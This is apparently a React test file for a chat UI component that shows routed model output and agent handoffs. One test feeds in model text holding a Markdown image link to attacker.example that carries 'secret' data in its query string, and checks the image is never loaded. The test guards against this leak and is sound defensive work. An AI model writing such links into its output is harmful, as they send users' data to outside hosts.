import { render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { expect, it, vi } from 'vitest'
import type { HandoffView, Turn } from '../types'
import { CallSlip } from './CallSlip'

function turnWith(step: {
  text?: string
  imageUrl?: string | null
  handoff?: HandoffView | null
}): Turn {
  return {
    key: 'turn',
    number: 1,
    prompt: 'synthetic prompt',
    route: { target: 'muse-spark', reason: 'fits', alternatives: [], steps: [], routed_by: 'router' },
    status: 'done',
    steps: [
      {
        id: 'step',
        target: 'muse-spark',
        servedBy: null,
        text: step.text ?? '',
        imageUrl: step.imageUrl ?? null,
        fallbacks: [],
        error: null,
        handoff: step.handoff ?? null,
      },
    ],
  } as Turn
}

it('never loads an image a model wrote into its Markdown', () => {
  const text = 'Done. ![x](https://attacker.example/leak?data=secret)'

  render(<CallSlip turn={turnWith({ text })} names={new Map()} />)

  expect(screen.getByText(/Done\./)).toBeInTheDocument()
  expect(screen.queryByRole('img')).toBeNull()
})

it("still shows the image Orin generated", () => {
  const imageUrl = `/api/images/${'a'.repeat(32)}.png`

  render(<CallSlip turn={turnWith({ imageUrl })} names={new Map()} />)

  expect(screen.getByRole('img')).toHaveAttribute('src', imageUrl)
})

const HANDOFF: HandoffView = {
  id: 'h1',
  agentId: 'codex',
  name: 'Codex',
  status: 'open',
  result: null,
}

it('says who has a handed-off task and lets the owner cancel it', async () => {
  const onCancel = vi.fn()

  render(
    <CallSlip turn={turnWith({ handoff: HANDOFF })} names={new Map()} onCancelHandoff={onCancel} />,
  )
  await userEvent.click(screen.getByRole('button', { name: 'Cancel' }))

  expect(screen.getByRole('status')).toHaveTextContent('Handed to Codex.')
  expect(onCancel).toHaveBeenCalledWith('h1')
})

it("shows the agent's result once it finishes, with nothing left to cancel", () => {
  const handoff: HandoffView = { ...HANDOFF, status: 'done', result: 'Approved with **two** notes' }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onCancelHandoff={vi.fn()} />)

  expect(screen.getByRole('status')).toHaveTextContent('Codex finished.')
  expect(screen.getByText('two').tagName).toBe('STRONG')
  expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
})

it.each([
  ['timed_out', 'ran past its time limit twice'],
  ['over_budget', 'Codex went past this task'],
] as const)('says why Orin took back a %s task, with nothing left to cancel', (status, text) => {
  const handoff: HandoffView = { ...HANDOFF, status }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onCancelHandoff={vi.fn()} />)

  expect(screen.getByRole('status')).toHaveTextContent(text)
  expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
})

it('names a role in the route as one of its agents', () => {
  const turn = turnWith({})
  turn.steps = [{ ...turn.steps[0], target: 'role:coding' }]

  render(<CallSlip turn={turn} names={new Map()} />)

  expect(screen.getByText('a coding agent')).toBeInTheDocument()
})
